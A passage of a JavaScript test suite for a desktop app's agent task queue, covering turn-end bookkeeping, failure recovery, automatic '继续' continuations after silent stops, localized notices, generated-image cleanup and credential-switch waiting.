  assert.deepEqual(turnEndWrites(spy.calls), [], 'the failure stays held, not completed');
  r.session.send = async () => { throw new Error('vendor failed'); };
  for (let i = 0; i < 100 && !r.response.writableEnded; i += 1) { t.mock.timers.tick(500); await settle(); }
  await settle();
  assert.equal(turnEndWrites(spy.calls).length, 1, 'committed once by the give-up');
  assert.ok(turnEndWrites(spy.calls)[0].atMs >= before && turnEndWrites(spy.calls)[0].atMs <= after, 'at the failed turn\'s end');
  assert.equal(r.errorRows().length, 1);
  t.mock.timers.reset();
  await r.h.queue.dispose();
});

test('failed turn tail: an earlier generation\'s done does not end the next turn', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  await enqueue(h, 'tail-next', { clientId: 'failed-input', text: 'first' });
  const session = h.maker.getSession('tail-next');
  const failedGeneration = session.generation;
  session.emit({ type: 'error', data: { message: 'upstream failed', isTerminal: true }, sessionTurnGeneration: failedGeneration });
  await waitFor(() => !h.queue.projection('tail-next').turnInProgress);
  await h.queue.enqueue('tail-next', { clientId: 'next-input', text: 'second' });
  await h.queue.resume('tail-next');
  await waitFor(() => session.sent.length === 2);
  assert.ok(session.generation > failedGeneration);
  const published = h.events.length;
  session.emit({ type: 'done', data: {}, sessionTurnGeneration: failedGeneration });
  await settle();
  assert.equal(h.queue.projection('tail-next').turnInProgress, true, 'the next turn is still running');
  assert.equal(h.events.slice(published).some(event => event.type === 'done'), false, 'no done reaches the clients');
  session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation });
  await waitFor(() => !h.queue.projection('tail-next').turnInProgress);
});

for (const newerTurn of [false, true]) {
  test(`list activity: a context recovery that finally fails ${newerTurn ? 'after a newer turn started leaves that turn its own write' : 'commits the held end time'}`, { timeout: 10_000 }, async t => {
    const spy = activitySpy();
    let fail;
    const failed = new Promise(resolve => { fail = resolve; });
    let started;
    const recovering = new Promise(resolve => { started = resolve; });
    const r = recoveryHarness(t, { claim: (_id, _turn, recoverable) => (recoverable ? 'claimed' : 'idle'),
      tryRecover: async () => { started(); await failed; return false; } }, { touchSessionActivity: spy.touchSessionActivity });
    const id = newerTurn ? 'recovery-newer' : 'recovery-failed';
    await r.h.queue.enqueue(id, { clientId: `${id}-input`, text: 'long task' });
    await waitFor(() => r.h.maker.sessions.get(id)?.sent.length === 1);
    const session = r.h.maker.sessions.get(id);
    session.emit({ type: 'status', data: { isRunning: true }, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    const before = Date.now();
    session.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    const after = Date.now();
    await recovering;
    assert.deepEqual(turnEndWrites(spy.calls), [], 'held while the recovery owns the turn');
    if (newerTurn) {
      await r.h.queue.enqueue(id, { clientId: `${id}-next`, text: 'next' });
      await waitFor(() => session.sent.length === 2);
      session.emit({ type: 'status', data: { isRunning: true }, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    }
    fail();
    await waitFor(() => r.errorRows(id).length === 1);
    await settle();
    if (!newerTurn) {
      assert.equal(turnEndWrites(spy.calls).length, 1, 'committed once by the final failure');
      assert.ok(turnEndWrites(spy.calls)[0].atMs >= before && turnEndWrites(spy.calls)[0].atMs <= after);
      return;
    }
    assert.deepEqual(turnEndWrites(spy.calls), [], 'the old owner is not the current turn: nothing is committed');
    const beforeDone = Date.now();
    session.emit({ type: 'text', data: { text: 'next answer', isFinal: true }, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    await settle();
    assert.equal(turnEndWrites(spy.calls).length, 1, 'the newer turn writes at its own end');
    assert.ok(turnEndWrites(spy.calls)[0].atMs >= beforeDone);
    assert.equal(r.errorRows(id).length, 1);
  });
}

test('list activity: a failing product-turn step still ends the turn and writes its error row, with one warning', async t => {
  const warnings = [];
  const h = createHarness({ productTurnLog: { warn: (...args) => warnings.push(args) } });
  t.after(() => h.queue.dispose());
  await enqueue(h, 'guarded', { clientId: 'guarded-input', text: 'work' });
  const session = h.maker.getSession('guarded');
  session.getTurnGeneration = () => { throw new TypeError('generation unavailable'); };
  session.emit({ type: 'error', data: { message: 'provider failed', isTerminal: true } });
  await waitFor(() => !h.queue.projection('guarded').turnInProgress);
  assert.equal(h.persisted.filter(row => row.sessionId === 'guarded' && row.role === 'error').length, 1);
  assert.deepEqual(warnings, [['product turn bookkeeping failed', { sessionId: 'guarded', error: 'TypeError' }]]);
});

const retirementReceipt = session => ({ type: 'text', source: 'pi', runtimeRecovery: true,
  data: { isFinal: true, text: 'restart-cindy-to-refresh-packages' },
  sessionInstanceId: session.instanceId, sessionTurnGeneration: session.generation });

test('a runtime retirement that failed after its turn is saved and published as a notice in the user\'s language', { timeout: 30_000 }, async t => {
  bindHostUiText(() => ['zh-CN']);
  t.after(() => configureUiText((_key, fallback) => fallback));
  const f = await preparationFixture(t, 'retired');
  await f.endTurn();
  f.session.emitRuntimeRecovery(retirementReceipt(f.session));
  const notice = 'Pi 扩展未能完成刷新。请重启 Cindy 后再使用 Pi。';
  await waitFor(() => f.rows('assistant').includes(notice));
  assert.deepEqual(f.rows('assistant'), [notice]);
  assert.deepEqual(f.published.filter(event => event.type === 'text').map(event => event.data.text), [notice]);
});

test('a Claude Code helper notice is saved and published in the user\'s language', { timeout: 30_000 }, async t => {
  bindHostUiText(() => ['zh-CN']);
  t.after(() => configureUiText((_key, fallback) => fallback));
  const f = await preparationFixture(t, 'helper-notice');
  const fallback = 'cindy_helper is enabled but unavailable in this task. Task result reporting may be unavailable.';
  f.turnEvent({ type: 'error', source: 'claude-code', data: { code: 'CINDY_EXPECTED_HELPER_UNAVAILABLE', message: fallback, isTerminal: false } });
  f.turnEvent({ type: 'text', source: 'claude-code', standaloneText: true, data: { code: 'CINDY_EXPECTED_HELPER_UNAVAILABLE', text: fallback, isFinal: true } });
  await f.endTurn();
  const notice = '此任务已启用 cindy_helper，但目前不可用，任务结果可能无法回传。';
  await waitFor(() => f.rows('assistant').includes(notice));
  assert.deepEqual(f.rows('assistant'), [notice]);
  const errors = f.published.filter(event => event.type === 'error');
  assert.equal(errors.length, 1);
  assert.equal(errors[0].data.message, notice);
  assert.equal(JSON.stringify(f.published).includes(fallback), false);
});

test('a runtime retirement receipt after the owner changed saves and publishes nothing', { timeout: 30_000 }, async t => {
  let otherOwner = null;
  const f = await preparationFixture(t, 'retired-owner', { getOwner: () => otherOwner ?? getCurrentDbClientSnapshot() });
  await f.endTurn();
  const before = f.published.length;
  otherOwner = { userId: 'another-owner' };
  f.session.emitRuntimeRecovery(retirementReceipt(f.session));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(f.published.length, before);
  assert.deepEqual(f.rows('assistant'), []);
  otherOwner = null;
});

test('deleting a task releases only its own generated-image references; another task\'s use of the same image stays', { timeout: 30_000 }, async t => {
  const a = await generatedImageFixture(t, 'image-delete-a');
  const b = await a.openTask('image-delete-b');
  a.emitImage({ data: PNG_1X1 });
  b.emitImage({ data: PNG_1X1 });
  await Promise.all([a.holds[0], b.holds[0]]);
  const hash = createHash('sha256').update(Buffer.from(PNG_1X1, 'base64')).digest('hex');
  await waitFor(() => a.refs().length === 2);
  await a.db.deleteTask('image-delete-a');
  await recoverGeneratedImagesForHistory('image-delete-a');
  assert.deepEqual(a.refs(), [{ hash, ref_kind: 'session-attachment', ref_id: 'image-delete-b' }]);
  assert.ok(existsSync(hostBlobStore.resolveSafe(resultOf(b.rows()[1]).xdt_image_url).absPath), 'the shared bytes stay');
});

test('the startup reconcile keeps an image the history still references and clears one no task references', { timeout: 30_000 }, async t => {
  const kept = await generatedImageFixture(t, 'image-kept');
  const orphan = await kept.openTask('image-orphan');
  kept.emitImage({ data: PNG_1X1 });
  orphan.emitImage({ data: PNG_1X1 });
  await Promise.all([kept.holds[0], orphan.holds[0]]);
  await waitFor(() => kept.refs().length === 2);
  await kept.db.deleteTask('image-orphan');
  await reconcileGeneratedImageRecovery();
  const hash = createHash('sha256').update(Buffer.from(PNG_1X1, 'base64')).digest('hex');
  assert.deepEqual(kept.refs(), [{ hash, ref_kind: 'session-attachment', ref_id: 'image-kept' }]);
  assert.equal(resultOf(kept.rows()[1]).native_image_delivery.state, 'stored');
});

test('reading the history recovers a generated image whose delivery failed, once its source is there', { timeout: 30_000 }, async t => {
  const f = await generatedImageFixture(t, 'image-recover');
  const file = path.join(f.db.root, 'generated image.png');
  f.emitImage({ path: file });
  await f.holds[0];
  assert.deepEqual(resultOf(f.rows()[1]).native_image_delivery.state, 'failed');
  writeFileSync(file, Buffer.from(PNG_1X1, 'base64'));
  await readMessagesList('image-recover');
  await drainGeneratedImageRecovery();
  assert.equal(resultOf(f.rows()[1]).native_image_delivery.state, 'stored');
  const hash = createHash('sha256').update(Buffer.from(PNG_1X1, 'base64')).digest('hex');
  assert.equal(resultOf(f.rows()[1]).xdt_image_url, `cindy-media://blobs/${hash}.png`);
  assert.deepEqual(f.refs(), [{ hash, ref_kind: 'session-attachment', ref_id: 'image-recover' }]);
});

test('reading history during a desktop hold defers image recovery until release', { timeout: 30_000 }, async t => {
  const id = 'image-recover-held';
  const f = await generatedImageFixture(t, id);
  const file = path.join(f.db.root, 'generated image.png');
  f.emitImage({ path: file });
  await f.holds[0];
  await f.endTurn();
  await waitFor(() => !f.h.queue.projection(id).turnInProgress);
  const before = f.rows();
  assert.equal(resultOf(before[1]).native_image_delivery.state, 'failed');
  writeFileSync(file, Buffer.from(PNG_1X1, 'base64'));
  f.h.queue.holdForDesktop('Desktop is using the profile');
  assert.ok((await readMessagesList(id)).length > 0, 'history remains available');
  await recoverGeneratedImagesForHistory(id);
  assert.deepEqual(f.rows(), before);
  assert.deepEqual(f.refs(), []);

  assert.equal(await f.h.queue.releaseDesktopHold(), true);
  await f.resumeImageRecovery();
  assert.equal(resultOf(f.rows()[1]).native_image_delivery.state, 'stored');
  assert.equal(f.refs().length, 1);
});

test('a dismissal from another task\'s runtime leaves this task\'s card pending and unsaved', { timeout: 30_000 }, async t => {
  const f = await preparationFixture(t, 'card-owner');
  await f.db.createTask('card-other');
  await enqueue(f.h, 'card-other', { clientId: 'card-other-input', text: 'go' });
  const other = f.h.maker.getSession('card-other');
  const answer = f.session.interactionListener({ requestId: 'question-own', kind: 'ask_user_question',
    questions: [{ question: 'Which one?', options: [] }] }, new AbortController().signal);
  await waitFor(() => f.interactions.pending('card-owner').length === 1 && f.rows('ask_user').length === 1);
  other.emit({ type: 'interaction_dismissed', data: { requestId: 'question-own', reason: 'question_withdrawn', withdrawalReason: 'not this task' } });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(f.interactions.pending('card-owner').length, 1);
  assert.notEqual(f.rows('ask_user')[0].status, 'cancelled');
  f.session.emit({ type: 'interaction_dismissed', data: { requestId: 'question-own', reason: 'question_withdrawn' } });
  await waitFor(() => f.interactions.pending('card-owner').length === 0);
  assert.deepEqual(await answer, { kind: 'ask_user_question', answers: {}, dismissed: true });
});

const SILENT_STOP_DONE = { type: 'done', data: { silentStop: true } };
async function silentStopHarness(t, { disabled = false, failBanner = false, queue = {} } = {}) {
  const profile = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-silent-stop-'));
  if (disabled) writeFileSync(path.join(profile, SILENT_STOP_AUTO_RESUME_SETTINGS_FILE), JSON.stringify({ enabled: false }));
  const spy = activitySpy();
  const hub = createEventHub();
  const publishing = failBanner ? { publish(event) {
    if (event.type === 'error' && event.data?.reason === 'silent-stop-exhausted') throw new Error('event hub failed');
    hub.publish(event);
  } } : hub;
  const h = createHarness({ hub: publishing, userDataDir: () => profile, touchSessionActivity: spy.touchSessionActivity,
    hasAssistantProgressAfter: async () => true, ...queue });
  t.after(async () => { t.mock.timers.reset(); await h.queue.dispose(); rmSync(profile, { recursive: true, force: true }); });
  const writes = [];
  const response = Object.assign(new EventEmitter(), {
    writableEnded: false, headersSent: false,
    writeHead() { this.headersSent = true; },
    write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); },
  });
  const chat = createChatHandler({ events: hub, readSession: async id => ({ id, status: 'active' }),
    enqueue: (id, input) => h.queue.enqueue(id, input), inputStatus: (id, clientId) => h.queue.inputStatus(id, clientId) });
  await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: 's', clientId: 'a', prompt: 'long job' }))]), response);
  await waitFor(() => h.maker.sessions.get('s')?.sent.length === 1);
  const session = h.maker.sessions.get('s');
  t.mock.timers.enable({ apis: ['setTimeout', 'Date'], now: Date.now() });
  const streamed = () => writes.filter(w => w.startsWith('data:')).map(w => JSON.parse(w.slice(5)));
  const stamp = () => {
    const token = session.sendOptions.at(-1)?.turnAttemptToken;
    return { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId,
      ...(typeof token === 'number' ? { turnAttemptToken: token } : {}) };
  };
  const turn = async (text, done = SILENT_STOP_DONE) => {
    session.emit({ type: 'status', data: { isRunning: true }, ...stamp() });
    session.emit({ type: 'text', data: { text, isFinal: true }, ...stamp() });
    session.emit({ type: 'status', data: { isRunning: false }, ...stamp() });
    session.emit({ ...done, ...stamp() });
    await settle();
  };
  const decide = async () => { t.mock.timers.tick(SILENT_STOP_DECISION_DELAY_MS); await settle(); };
  const sent = count => settleUntil(() => session.sent.length >= count, `${count} message(s) sent to the engine`);
  const ended = () => settleUntil(() => r.response.writableEnded, 'the stream ends');
  const r = { h, session, response, streamed, spy, turn, decide, sent, ended,
    rows: role => h.persisted.filter(row => row.role === role),
    turnEnds: () => turnEndWrites(spy.calls).map(call => call.atMs) };
  return r;
}

for (const source of ['claude', 'codex']) test(`silent stop: repeated breaker ends once and a completed ${source} reply re-arms recovery`, async t => {
  const r = await silentStopHarness(t);
  let sends = 1;
  const send = async clientId => {
    await r.h.queue.enqueue('s', { clientId, text: 'next' });
    await r.sent(++sends);
  };
  const stop = async () => {
    t.mock.timers.tick(6_000);
    await r.turn('');
    await r.decide();
  };
  const settled = () => settleUntil(() => !r.h.queue.projection('s').turnInProgress, 'the turn ends');
  for (let input = 0; input < 3; input++) {
    if (input > 0) await send(`input-${input}`);
    for (let continuation = 0; continuation < 2; continuation++) {
      await stop();
      await r.sent(++sends);
    }
    await stop();
    await settled();
  }
  const breakerRows = () => r.rows('error').filter(row => row.content.silentStopFailureCause === 'session-breaker');
  assert.equal(breakerRows().length, 1);
  await send('still-broken');
  await stop();
  await settled();
  assert.equal(breakerRows().length, 1, 'another turn does not persist a duplicate error');
  await send('productive');
  await r.turn('done', { type: 'done', source, data: { raw: { status: 'completed' }, result: 'done' } });
  await settled();
  await send('new-request');
  await stop();
  await r.sent(++sends);
  assert.equal(r.session.sent.at(-1), '继续', 'the completed reply re-enabled automatic recovery');
});

test('silent stop: the turn continues on a new generation with a hidden 继续; the stream and the activity time follow it to its end', async t => {
  const r = await silentStopHarness(t);
  await r.turn('half done');
  assert.equal(r.response.writableEnded, false, 'the stream waits for the decision');
  assert.equal(r.h.queue.projection('s').turnInProgress, true, 'the turn still runs');
  assert.equal(r.session.continuationClaim, 1, 'the runtime keeps its generation for the continuation');
  assert.deepEqual(r.turnEnds(), [], 'the end is held');
  await r.decide();
  await r.sent(2);
  assert.equal(r.session.sent[1], '继续');
  assert.deepEqual(r.rows('user').filter(row => row.content === '继续').map(row => row.agentMeta),
    [{ delivery: 'turn', autoResume: true }], 'one hidden user row, marked as automatic');
  t.mock.timers.tick(1_000);
  const continuationEnd = Date.now();
  await r.turn('the rest', { type: 'done', data: {} });
  await r.ended();
  assert.ok(r.streamed().some(e => e.type === 'text' && e.data?.text === 'the rest'), 'the continuation reaches the stream');
  await settle();
  assert.deepEqual(r.turnEnds(), [continuationEnd], 'written once, at the continuation\'s end');
  assert.equal(r.h.queue.projection('s').turnInProgress, false);
});

test('silent stop: once the continuations are spent the turn pauses with the 继续 banner, its marker row written once', async t => {
  const r = await silentStopHarness(t);
  await r.turn('one');
  await r.decide();
  await r.sent(2);
  t.mock.timers.tick(6_000);
  await r.turn('two');
  await r.decide();
  await r.sent(3);
  t.mock.timers.tick(6_000);
  const doneAt = Date.now();
  await r.turn('three');
  await r.decide();
  await r.ended();
  assert.equal(r.session.sent.length, 3, 'no third continuation for one message');
  assert.deepEqual(r.rows('error').map(row => [row.content.reason, row.content.silentStopFailureCause]),
    [['silent-stop-exhausted', 'budget']]);
  assert.ok(r.streamed().some(e => e.type === 'error' && e.data?.reason === 'silent-stop-exhausted'), 'the banner reaches the clients');
  await settleUntil(() => !r.h.queue.projection('s').turnInProgress, 'the turn ends');
  assert.deepEqual(r.turnEnds(), [doneAt], 'written once, at the stopped turn\'s end');
});

for (const outcome of ['committed', 'write rejected', 'owner changed']) {
  test('silent stop: the banner receipt matches only its SQLite row (' + outcome + ')', { timeout: 30_000 }, async original => {
    const t = lifoCleanup(original);
    const db = await recoveryDatabase(t);
    await db.createTask('s');
    const bumpOwner = () => commitVolatileAppSession('cloud', getActiveDataOwnerPushStamp().dataOwnerId, true);
    const r = await silentStopHarness(t, { queue: {
      getOwner: getCurrentDbClientSnapshot, readOwnerStamp: getActiveDataOwnerPushStamp,
      async persistMessage(id, row, options) {
        if (row.content?.reason !== 'silent-stop-exhausted') return db.persistMessage(id, row, options);
        assert.deepEqual(db.errorRows(id), []);
        if (outcome === 'write rejected') throw new Error('fixture write failed');
        const persisted = await db.persistMessage(id, row, options);
        if (outcome === 'owner changed') bumpOwner();
        return persisted;
      },
    } });
    const sequence = [];
    const events = createEventHub();
    const cursor = events.replay({});
    t.after(r.h.onHubEvent(event => events.publish(event)));
    t.after(r.h.onHubEvent(event => {
      if (event.type === 'input_projection' || (event.type === 'error' && event.data?.reason === 'silent-stop-exhausted')) sequence.push(event);
    }));
    for (const [segment, value] of ['one', 'two', 'three'].entries()) {
      if (segment) t.mock.timers.tick(6_000);
      await r.turn(value);
      await r.decide();
      if (segment < 2) await r.sent(segment + 2);
    }
    await settleUntil(() => !r.h.queue.projection('s').turnInProgress, 'the turn ends');
    const error = r.streamed().find(event => event.type === 'error' && event.data?.reason === 'silent-stop-exhausted');
    if (outcome === 'owner changed') {
      assert.equal(error, undefined);
      assert.equal(db.errorRows('s').length, 1);
      const token = 'fixture-only';
      const instanceId = 'fixture-silent-stop';
      const server = createHostServer({ events, instanceId, token, readSessionOwnerStamp: getActiveDataOwnerPushStamp });
      await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
      t.after(() => { server.closeAllConnections(); server.close(); });
      const owner = getActiveDataOwnerPushStamp();
      const response = await fetch('http://127.0.0.1:' + server.address().port + '/events?protocol=2&since=0&runtime=' + cursor.runtime, {
        headers: { authorization: 'Bearer ' + token, 'x-cindy-host-instance': instanceId,
          'x-cindy-host-owner': owner.dataOwnerId, 'x-cindy-host-owner-generation': String(owner.ownerGeneration) },
        signal: AbortSignal.timeout(5000),
      });
      assert.equal(response.status, 200);
      let stream = '';
      for await (const chunk of response.body.pipeThrough(new TextDecoderStream())) {
        stream += chunk;
        if (stream.includes('"phase":"ready"')) break;
      }
      const frames = stream.split('\n').filter(line => line.startsWith('data: ')).map(line => JSON.parse(line.slice(6)));
      assert.equal(frames[0].reason, null);
      assert.equal(frames.filter(event => event.type === 'input_receipt' && event.inputClientId === 'a' && event.status === 'recorded').length, 0);
      assert.equal(r.response.writableEnded, false);
      return;
    }
    assert.ok(error);
    const instance = error.data.errorInstanceId;
    if (outcome === 'write rejected') {
      assert.equal(instance, undefined);
      assert.deepEqual(db.errorRows('s'), []);
      return;
    }
    assert.equal(typeof instance, 'string');
    const banner = sequence.findIndex(event => event.type === 'error');
    assert.ok(banner >= 0);
    assert.deepEqual(sequence.slice(banner + 1).filter(event => event.type === 'input_projection' && !event.projection.error)
      .map(event => event.projection.hostProjectionVersion?.sequence), []);
    const [row] = db.errorRows('s');
    assert.equal(r.h.queue.readErrorBinding('s', instance), row.client_id);
    assert.equal(r.h.queue.readErrorBinding('s', error.data.message), undefined);
    bumpOwner();
    assert.equal(r.h.queue.readErrorBinding('s', instance), undefined);
  });
}

test('silent stop: a decision that fails before its settle still ends the turn, and the next input runs', async t => {
  const r = await silentStopHarness(t, { failBanner: true, queue: { readOwnerStamp: getActiveDataOwnerPushStamp } });
  await r.turn('one');
  await r.decide();
  await r.sent(2);
  t.mock.timers.tick(6_000);
  await r.turn('two');
  await r.decide();
  await r.sent(3);
  t.mock.timers.tick(6_000);
  await r.turn('three');
  await r.decide();
  await settleUntil(() => !r.h.queue.projection('s').turnInProgress, 'the turn ends');
  await r.ended();
  assert.ok(r.streamed().some(e => e.type === 'input_receipt' && e.status === 'recorded'), 'the stream ends with the recorded receipt');
  assert.equal(r.session.continuationClaim, null, 'the claim is released');
  await r.h.queue.enqueue('s', { clientId: 'b', text: 'next' });
  await r.sent(4);
  assert.equal(r.session.sent[3], 'next');
});

test('silent stop: a message sent within the decision window takes over; the stopped turn ends once, at its done', async t => {
  const r = await silentStopHarness(t);
  const doneAt = Date.now();
  await r.turn('half done');
  await r.h.queue.enqueue('s', { clientId: 'b', text: 'something else' });
  await r.decide();
  await r.sent(2);
  assert.equal(r.session.sent[1], 'something else', 'the message runs, no continuation');
  await r.ended();
  assert.ok(r.streamed().some(e => e.type === 'input_receipt' && e.status === 'recorded'));
  assert.deepEqual(r.turnEnds(), [doneAt]);
});

test('silent stop: with the continuation switched off in the profile, the turn ends as a done after the decision', async t => {
  const r = await silentStopHarness(t, { disabled: true });
  const doneAt = Date.now();
  await r.turn('half done');
  await r.decide();
  await r.ended();
  assert.equal(r.session.sent.length, 1, 'no continuation');
  assert.deepEqual(r.rows('error'), []);
  assert.deepEqual(r.turnEnds(), [doneAt]);
  assert.equal(r.session.continuationClaim, null, 'the claim is released');
});

test('silent stop: a throwing subscriber cannot block the next subscriber or the input receipt', async t => {
  const r = await silentStopHarness(t, { disabled: true });
  const notifications = [];
  const offFirst = r.h.queue.onSilentStopSettled('s', () => {
    throw new Error('fixture silent-stop subscriber failure');
  });
  const offSecond = r.h.queue.onSilentStopSettled('s', (id, reason) => notifications.push([id, reason]));
  try {
    await r.turn('half done');
    await r.decide();
    await r.ended();

    assert.deepEqual(notifications, [['s', 'skip']]);
    assert.deepEqual(r.streamed().filter(event => event.type === 'input_receipt')
      .map(({ sessionId, clientId, status }) => ({ sessionId, clientId, status })),
      [{ sessionId: 's', clientId: 'a', status: 'recorded' }]);
  } finally {
    offSecond();
    offFirst();
  }
});

test('silent stop: a resumed turn that stops silently continues too; the stream of the input it resumed ends with it', async t => {
  const r = await silentStopHarness(t);
  r.session.emit({ type: 'text', data: { text: 'half done', isFinal: true }, ...{ sessionTurnGeneration: r.session.generation } });
  r.session.emit({ type: 'error', data: INTERRUPTION, sessionTurnGeneration: r.session.generation });
  await settle();
  for (let i = 0; i < 100 && r.session.sent.length < 2; i += 1) { t.mock.timers.tick(500); await settle(); }
  await r.sent(2);
  await r.turn('resumed half');
  assert.equal(r.response.writableEnded, false);
  await r.decide();
  await r.sent(3);
  assert.equal(r.session.sent[2], '继续');
  t.mock.timers.tick(1_000);
  const continuationEnd = Date.now();
  await r.turn('the rest', { type: 'done', data: {} });
  await r.ended();
  assert.deepEqual(r.rows('error'), [], 'no error row: the resume and the continuation answered the input');
  await settle();
  assert.deepEqual(r.turnEnds(), [continuationEnd], 'the activity time once, at the continuation\'s end');
});

test('silent stop: the caller leaving during the decision does not stop the continuation', async t => {
  const r = await silentStopHarness(t);
  await r.turn('half done');
  r.response.emit('close');
  await r.decide();
  await r.sent(2);
  assert.equal(r.session.sent[1], '继续');
  await r.turn('the rest', { type: 'done', data: {} });
  await settleUntil(() => !r.h.queue.projection('s').turnInProgress, 'the turn ends');
});

async function waitForOtherTasksCredentials(t, queue = {}) {
  const h = createHarness(queue);
  t.after(async () => { t.mock.timers.reset(); await h.queue.dispose(); });
  await enqueue(h, 'blocker', { clientId: 'a1', text: 'long job' });
  const create = h.maker.createSession;
  let refused = 0;
  h.maker.createSession = async opts => {
    if (opts.id === 'waiter' && refused === 0) {
      refused += 1;
      throw new CredentialModeSwitchBusyError(['blocker']);
    }
    return create(opts);
  };
  t.mock.timers.enable({ apis: ['setTimeout'] });
  await h.queue.enqueue('waiter', { clientId: 'b1', text: 'needs the switch' });
  await settleUntil(() => h.queue.projection('waiter').credentialSwitchWait?.clientId === 'b1', 'the input waits for the switch');
  return h;
}

async function finishCredentialBlocker(h) {
  h.maker.getSession('blocker').emit({ type: 'done', data: {} });
  await settleUntil(() => !h.queue.projection('blocker').turnInProgress, 'the blocking turn ends');
  await settle();
}

test('credential switch: a task waiting for another task\'s turn sends once that turn ends', async t => {
  const h = await waitForOtherTasksCredentials(t);
  await finishCredentialBlocker(h);
  await settleUntil(() => h.maker.getSession('waiter')?.sent.length, 'the waiting input reaches its engine');
  assert.equal(h.maker.getSession('waiter')?.sent.length, 1, 'the waiting input reaches its engine when the blocking turn ends');
});

for (const [boundary, enter] of [
  ['profile hold', queue => queue.holdForDesktop(HELD)],
  ['beginStop', queue => queue.beginStop()],
]) {
  test(`credential switch: a blocker ending during ${boundary} leaves the other task queued`, async t => {
    const h = await waitForOtherTasksCredentials(t);
    enter(h.queue);
    await finishCredentialBlocker(h);
    assert.deepEqual(h.maker.getSession('waiter')?.sent ?? [], []);
    assert.equal(h.queue.projection('waiter').credentialSwitchWait?.clientId, 'b1');
  });
}

test('scheduled remote device task auto-recovers once after transient cold-start LAZY_CREATE_FAILED', async () => {
  const scheduledRow = {
    id: 'sched-remote-restart',
    status: 'active',
    source: 'scheduler',
    agentDeviceId: 'dev-remote-peer',
    remoteHostId: null,
    agentKind: 'claude-code',
    model: 'stored-model',
    workingDir: os.tmpdir(),
    providerId: 'xd',
    permissionMode: 'ask',
    planModeEnabled: false,
  };
  let createCalls = 0;
  let scheduledRetryFn = null;
  const h = createHarness({
    supportsDeviceAgent: true,
    remoteStartupRecoveryDelayMs: () => 0,
    remoteStartupRecoverySetTimer: (fn) => {
      scheduledRetryFn = fn;
      return setTimeout(() => {}, 0);
    },
    readSession: async () => scheduledRow,
  });
  const realCreate = h.maker.createSession.bind(h.maker);
  const retriedSent = Promise.withResolvers();
  h.maker.createSession = async (opts) => {
    createCalls += 1;
    if (createCalls === 1) throw new Error('[TIMEOUT] remote peer restarting');
    const session = await realCreate(opts);
    const origSend = session.send.bind(session);
    session.send = async (...args) => {
      const res = await origSend(...args);
      retriedSent.resolve();
      return res;
    };
    return session;
  };
  const projections = [];
  const off = h.onHubEvent((event) => {
    if (event.type === 'queue_projection' && event.sessionId === scheduledRow.id) {
      projections.push(event.projection);
    }
  });
  try {
    await h.queue.enqueue(scheduledRow.id, { clientId: 'sched-cold-1', text: 'run scheduled job' });
    await settleUntil(
      () => scheduledRetryFn !== null || h.queue.projection(scheduledRow.id).error !== null,
      'first cold-start attempt settles',
    );
    assert.equal(createCalls, 1);
    const pendingBeforeRetry = h.queue.projection(scheduledRow.id).autoResumePending;
    assert.equal(
      pendingBeforeRetry?.reason === 'remote-startup-restart-recovery' && pendingBeforeRetry?.attempt === 1,
      true,
      `expected remote-startup-restart-recovery takeover, got autoResumePending=${JSON.stringify(pendingBeforeRetry)}, error=${JSON.stringify(h.queue.projection(scheduledRow.id).error)}`,
    );
    assert.equal(typeof scheduledRetryFn, 'function', 'expected scheduled retry callback');
    scheduledRetryFn();
    await retriedSent.promise;
    await settleUntil(() => !h.queue.projection(scheduledRow.id).autoResumePending, 'auto-resume clears after dispatch');
    const live = h.maker.getSession(scheduledRow.id);
    assert.ok(live, 'expected remote session to be created on automatic retry');
    assert.deepEqual(live.sent, ['run scheduled job']);
    assert.equal(createCalls, 2);
    assert.equal(h.queue.projection(scheduledRow.id).error, null);
    assert.equal(h.queue.projection(scheduledRow.id).autoResumePending, undefined);
  } finally {
    off();
    await h.queue.dispose();
  }
});

for (const taken of [false, true]) {
  test(`shared model task: each later message confirms its place, and ${taken ? 'a new place restarts the session' : 'an unchanged place keeps the session'}`, async () => {
    const row = {
      id: 'shared-task', status: 'active', source: 'desktop', agentDeviceId: 'share:abc', remoteHostId: null,
      agentKind: 'claude-code', model: 'stored-model', workingDir: os.tmpdir(), providerId: 'shared-provider',
      permissionMode: 'ask', planModeEnabled: false,
    };
    const renewed = [];
    const h = createHarness({
      supportsDeviceAgent: true,
      readSession: async () => row,
      admitLocalRoute: async () => assert.fail('a shared model is not a local route'),
      renewSharedModelTask: async (route, turn) => { turn.check(); renewed.push(route); return taken; },
    });
    const created = [];
    const realCreate = h.maker.createSession.bind(h.maker);
    h.maker.createSession = async (opts, ...rest) => {
      created.push(opts.agentDeviceId);
      const session = await realCreate(opts, ...rest);
      session.agentDeviceId = opts.agentDeviceId;
      return session;
    };
    try {
      await enqueue(h, row.id, { clientId: 'shared-1', text: 'first' });
      const first = h.maker.getSession(row.id);
      assert.deepEqual([created, first.sent, renewed], [['share:abc'], ['first'], []]);
      first.emit({ type: 'done', data: {}, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
      await settleUntil(() => !h.queue.projection(row.id).active, 'the first turn ends');
      await enqueue(h, row.id, { clientId: 'shared-2', text: 'second' });
      await settleUntil(() => h.maker.getSession(row.id)?.sent.includes('second'), 'the second message is sent');
      const second = h.maker.getSession(row.id);
      assert.deepEqual(renewed, [{ sessionId: row.id, agentDeviceId: 'share:abc', providerId: 'shared-provider',
        model: 'stored-model', agentKind: 'claude-code' }]);
      assert.equal(second === first, !taken);
      assert.deepEqual(second.sent, taken ? ['second'] : ['first', 'second']);
      assert.deepEqual(created, taken ? ['share:abc', 'share:abc'] : ['share:abc']);
    } finally {
      await h.queue.dispose();
    }
  });
}

